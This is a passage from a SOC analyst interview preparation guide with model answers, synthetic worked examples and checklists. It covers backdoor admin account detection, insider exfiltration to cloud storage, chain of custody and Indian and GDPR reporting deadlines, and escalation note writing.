- **Benign look-alike:** an approved emergency change by an on-call admin, from their admin workstation, with a ticket raised soon after. Verification must use a known phone number or chat identity, not a reply to the suspicious account's email.
- **L1 vs L2:** L1 reports the two Event IDs. L2 joins them to the source, verifies out of band, and scopes what the new account did.

**Worked example:**
- **01:41:55** — DC-02 (10.10.1.11): 4624 type 3, `CORP\adm.s.rao`, Logon ID `0x8A21F`, source 10.40.5.91 (WS-OPS-091). `adm.s.rao` normally works from admin workstation 10.10.0.5.
- **01:47:12** — 4720: `svc_backup2` created; subject `adm.s.rao`, Logon ID `0x8A21F`.
- **01:47:40** — 4728: `svc_backup2` added to Domain Admins.
- **01:52** — 4768 TGT request for `svc_backup2` from 10.40.5.91. **01:55** — 4769 service ticket for `cifs/FS-01`.
- **02:20** — On the on-call phone number from the directory, `adm.s.rao` says: "Not me. I was asleep."
- **Verdict:** compromised privileged account used to create a backdoor admin (T1136.002, T1098, T1078.002).
- **Action:** 02:24 `svc_backup2` disabled and removed from Domain Admins; 02:26 `adm.s.rao` reset and sessions revoked; 02:30 WS-OPS-091 isolated; IR declared a major incident and is reviewing FS-01 access.

**Follow-up trap:**
"The creator is a real admin who says 'not me'. What next?" — **Treat that admin's account as compromised:** reset it, revoke sessions, and review the source host.

**Checklist:**
- [ ] I know 4720, 4728 (global), 4732 (local) and 4756 (universal).
- [ ] I can join a subject Logon ID to 4624 for the source IP.
- [ ] I verify changes only through a trusted channel.
- [ ] I check what the new account already did: 4624, 4768, 4769, 5136.
- [ ] I search the same hour for a second, quieter account.

---

### Q22. 4.2 GB to personal cloud storage, a week after resignation (source Q46)

**The question:**
"A workstation uploaded 4.2 GB to a personal cloud storage site in 30 minutes. How do you investigate? Twist: the user gave their resignation notice last week."

**Model answer:**
"First, the baseline: does this user normally upload large volumes? A RECOMMENDED starting alert is more than 500 MB per hour to unsanctioned storage, tuned to the environment. Second, which process made the connection: a browser, a sync tool, or an unknown binary? Third, what data left: file access logs, DLP events and recent archive creation, such as a `.7z` or `.zip` built just before the upload. Fourth, is it account compromise or insider activity? I check for impossible travel and new devices. If the session looks normal and the user is resigning, this is a possible insider case.

For the twist, the resignation changes the process, not the evidence standard. I bring in HR and legal according to policy, I limit the people who know, and I do not contact the user, because tipping them off can destroy evidence. I preserve proxy logs, endpoint telemetry and DLP records. This maps to T1567.002, Exfiltration to Cloud Storage. If personal data was involved, I flag it for privacy and legal review under laws such as India's DPDP Act 2023 or GDPR."

**Explanation:**
- **Evidence sources:** proxy (`bytes_out`, destination category), EDR network events by process, Sysmon 11 for archive creation, file server audit (5145 or file-access logs) for what was read, and DLP tags on the files.
- **Staging shape:** many reads from a share, then one large archive, then one large upload. That sequence (T1074 → T1560.001 → T1567.002) is far stronger than the upload alone.
- **Benign look-alikes:** a sanctioned backup tool, a video editor uploading to an approved platform, a personal photo upload. Each one is verified by what was uploaded, not by what the user says.
- **L1 vs L2:** L1 sees a big upload. L2 proves what data, how it was staged, and handles the human side correctly.

**Worked example:**
- **2026-12-09** — HR records the resignation of `v.pillai` (R&D).
- **2026-12-16 18:31–18:50** — File audit: `v.pillai` reads 2,140 files from `\\FS-RND\designs\`.
- **18:52** — Sysmon 11 on WS-RND-012 (10.40.11.12): `C:\Users\v.pillai\Downloads\notes_2026.7z`, 4.1 GB.
- **19:10–19:40** — Proxy: `chrome.exe` sends 4.2 GB to `file-share-cloud[.]example` (unsanctioned).
- **Sign-ins:** normal device, normal IP. No compromise signs.
- **DLP:** 1,870 of the files are labelled Confidential-Design; 12 contain customer contact lists.
- **Verdict:** probable insider exfiltration, T1567.002, with personal data involved.
- **Action:** 20:15 HR and legal engaged; evidence preserved with hashes; the domain blocked at the proxy fleet-wide; privacy team notified for DPDP review. The SOC does not contact the user.

**Follow-up trap:**
"The user says they were backing up personal photos. Do you close it?" — **Only after verifying what was uploaded.** A user's explanation is a claim, not evidence.

**Checklist:**
- [ ] I can state the RECOMMENDED baseline (>500 MB/hour to unsanctioned storage).
- [ ] I identify the uploading process, not just the host.
- [ ] I look for the read → archive → upload staging sequence.
- [ ] I know the insider rules: HR, legal, need-to-know, no tip-off.
- [ ] I flag personal data for DPDP Act 2023 or GDPR review.

---

### Q23. Chain of custody and the reporting clock (source Q47)

**The question:**
"What is chain of custody, and what are India's key reporting timelines? Twist: the incident was noticed at 02:10 IST on a Saturday. When is the CERT-In report due, who files it, and what does L2 hand over?"

**Model answer:**
"Chain of custody is a documented, unbroken record of who collected each piece of evidence, when, how it was handled, transferred and stored. It includes hashes, such as the SHA-256 of a disk or memory image recorded at acquisition and re-verified later, to prove integrity for legal or disciplinary use. Good practice: work on forensic copies, use write blockers for disks, timestamp everything in UTC, and keep access logs for the evidence store.

In India, the CERT-In Directions of April 2022 require reporting specified cyber incidents to CERT-In within six hours of noticing them, keeping ICT logs for 180 days, and synchronising clocks to NTP sources from NIC or NPL. Globally, GDPR requires notifying the supervisory authority within 72 hours of becoming aware of a personal-data breach, where required.

For the twist: noticed at 02:10 IST means the report is due by 08:10 IST, Saturday or not. The designated incident or compliance owner files it. L2 hands over a clean fact sheet early: what happened, when it was noticed, affected systems, indicators, actions taken, and what is still unknown."

**Explanation:**
- **A custody record has:** item ID, description, source host, collection method and tool, SHA-256, collector, time in UTC, storage location, and every transfer with both names and a timestamp.
- **UTC and IST:** 02:10 IST is 20:40 UTC on the previous day. Mixing the two time zones in one record is a classic error that weakens evidence.
- **Clock sync matters twice:** for correlation across logs, and because the CERT-In Directions require it.
- **DPDP Act 2023:** a personal data breach must be intimated to the Data Protection Board of India and to affected individuals. The exact form and timing follow the rules under the Act, and legal owns that decision.
- **L1 vs L2:** L1 knows "six hours". L2 calculates the deadline, knows who files, and produces the fact sheet that makes filing possible.

**Worked example — custody log entries (synthetic):**

| Item | Description | SHA-256 (synthetic) | Collected by | Time (UTC) | Stored |
|---|---|---|---|---|---|
| EV-01 | Memory image, FS-05 (10.70.1.15) | `3b7d...a91c` | L2 analyst K. Rao | 2026-12-18 20:52 (Dec 19 02:22 IST) | Evidence share, vault 2 |
| EV-02 | Ransom note `README_RESTORE.txt` | `c40e...17f2` | L2 analyst K. Rao | 2026-12-18 20:58 | Evidence share, vault 2 |
| EV-03 | Transfer of EV-01 to IR lead | hash re-verified, match | K. Rao → IR lead | 2026-12-18 23:40 | Forensic workstation FW-01 |

- **Deadline:** noticed 02:10 IST Saturday → CERT-In report due by 08:10 IST. Fact sheet handed to the reporting officer at 04:30 IST.

**Follow-up trap:**
"Does the L1 or L2 analyst file the CERT-In report?" — **Usually not.** Designated incident or compliance owners file it. But the SOC must escalate fast enough, with facts, that the six-hour window is met.

**Checklist:**
- [ ] I can list the fields of a chain-of-custody record.
- [ ] I hash evidence at collection and re-verify on every transfer.
- [ ] I know CERT-In: 6 hours, 180 days of logs, NTP sync to NIC or NPL.
- [ ] I know GDPR: 72 hours to the supervisory authority, where required.
- [ ] I can convert IST to UTC correctly under pressure.

---

### Q24. The escalation note for two readers (source Q48)

**The question:**
"How do you write a good escalation note or incident summary? Twist: two people will read it, the IR lead and the CISO, and you have two minutes to write it."

**Model answer:**
"A good escalation lets the reader act without re-investigating. I structure it as What, When, Where, Who, How, Impact, Actions taken, and Recommendation. I put the bottom line first: severity and the one decision I need.

For two readers, I write two layers. The top three lines are for the CISO: what happened, business impact, what is contained, and what decision is needed. Below that, the detail is for the IR lead: exact timestamps with time zone, hosts, IPs, accounts, Event IDs, the queries I ran, and links to the evidence.

I keep facts separate from assumptions. 'Confirmed' means I saw it in a log. 'Suspected' means it is my hypothesis, and I say what would confirm it. I list what is done and what is still open, so nobody repeats my work and nobody assumes a gap is covered."

**Explanation:**
- **Bottom line up front:** the busiest reader reads one line. Make it the right one.
- **Consistent time zone:** state it once at the top, and use it everywhere.
- **Evidence links:** a saved SIEM query or a case link beats a pasted screenshot.
- **Unknowns are data:** "data access cannot be proven because S3 data events are off" is a useful sentence, not a weakness.
- **L1 vs L2:** L1 describes the alert. L2 describes the incident, its scope and the next decision.

**Worked example:**

> **Severity: High. Contained at 14:28 IST. Decision needed: approve a mailbox-wide audit of 37 recipients.**
> CISO summary: one finance mailbox was taken over by a phishing page that bypassed MFA. No payments were changed. The attacker is locked out.
>
> **Detail (all times IST, 2026-12-16):**
> - **Confirmed:** 14:02 `a.sharma@corp.example` clicked `hxxps://sso-example[.]test/auth`; 14:04 credentials posted (proxy).
> - **Confirmed:** 14:11 sign-in from 198.51.100.44 (hosting ASN, first seen), MFA satisfied by token claim.
> - **Confirmed:** 14:13 inbox rule "RSS" moves all mail from `finance@corp.example` to RSS Feeds.
> - **Actions:** 14:26 sessions and tokens revoked; 14:28 password reset and rule removed; 15:05 two other clickers contained.
> - **Suspected:** the attacker read invoice threads between 14:11 and 14:26. To confirm: mailbox audit `MailItemsAccessed` review.
> - **Open:** 35 other recipients not yet confirmed clean.
> - **Evidence:** case INC-LAB-2311, saved queries Q-PHISH-01 and Q-SIGNIN-04.

**Follow-up trap:**
"Should you include your hypotheses?" — **Yes, but label them clearly as hypotheses,** separate from confirmed facts, with the step that would confirm them.

**Checklist:**
- [ ] I put severity and the needed decision in the first line.
- [ ] I write a three-line executive layer and a detailed analyst layer.
- [ ] I label every statement as confirmed or suspected.
- [ ] I list actions done and items still open.
- [ ] I state one time zone and use it throughout.

---

## L2 Readiness Checklist

### Section A: Endpoint, Malware and ATT&CK
- [ ] I can explain AV vs EDR and handle a silent agent as evidence (T1562.001).
- [ ] I know suspicious parent-child families and expected system parents.
- [ ] I can decode `-enc` PowerShell offline (Base64 → UTF-16LE) and use 4104.
- [ ] I can map five persistence mechanisms to ATT&CK and Event IDs, with audit prerequisites.
- [ ] I can read a Sysmon 10 access mask such as `0x1410` on `lsass.exe`.
- [ ] I check file reputation by hash and never upload sensitive files to public sandboxes.
- [ ] I can map a six-step chain and run the four-rung coverage test.
- [ ] I can list ransomware precursors and the T1490 final-stage signals.

### Section B: Identity, Cloud and Detection Engineering
- [ ] I can tell PtH (T1550.002) from PtT (T1550.003) and explain the KRBTGT double reset.
- [ ] I investigate impossible travel through tokens, devices and post-login actions.
- [ ] I handle MFA fatigue (T1621) including attacker-registered methods.
- [ ] I know the two DCSync GUIDs and the 4662-to-4624 Logon ID join.
- [ ] I know the key CloudTrail events, the 90-day Event history and the data-event gap.
- [ ] I can run an exposed-key investigation recursively across regions.
- [ ] I can say a Sigma rule out loud and describe its test plan.
- [ ] I can tune a rule with combined exclusions and prove it still detects.

### Section C: Incident Response and Scenarios
- [ ] I know NIST SP 800-61 Rev. 2 phases and what Rev. 3 (2025) changed.
- [ ] I can offer graded containment and recite the RFC 3227 order of volatility.
- [ ] I revoke sessions and tokens first in phishing compromises.
- [ ] I can find the remote encryptor behind a ransomware file server.
- [ ] I can join account-creation events to their source and verify out of band.
- [ ] I handle insider exfiltration with HR, legal and no tip-off.
- [ ] I know chain of custody, CERT-In 6 hours / 180 days, GDPR 72 hours and DPDP Act 2023.
- [ ] I write two-layer escalation notes with facts and hypotheses separated.

---

## Red Flags That Fail L2 Interviews

1. **Answering the classic question and ignoring the twist.** The twist is the real question.
2. **"I would escalate it."** At L2, you are the escalation. Say what you investigate and decide.
3. **Naming a log without a field.** "Check the logs" fails; "4662 properties with the Get-Changes-All GUID" passes.
4. **Trusting names and signatures.** `svchost.exe`, a signed binary, or a vendor name proves nothing without path, parent and context.
5. **Password reset as the whole answer** for identity compromise, without session and token revocation.
6. **Broad exclusions or disabling rules** to fix noise.
7. **Inventing certainty.** Saying "no data was accessed" when data events were never logged.
8. **Powering off hosts by reflex**, losing memory evidence.
9. **Uploading sensitive files to public sandboxes.**
10. **Wrong or invented facts:** made-up Event IDs, wrong ATT&CK IDs, or confusing GDPR's 72 hours with CERT-In's 6 hours.

---

## Five Questions to Ask the Interviewer

1. "What does L2 own here end to end: containment decisions, detection tuning, or both? Where does it hand over to IR?"
2. "Which telemetry do L2 analysts have direct query access to: EDR, Sysmon, identity logs, cloud audit logs?"
3. "How are detection changes made here? Is there version control, peer review and testing for rules?"
4. "What were the two most common incident types last quarter, and what changed after the lessons learned?"
5. "How does the team handle the CERT-In six-hour window at night and on weekends? Who is the designated reporting owner?"
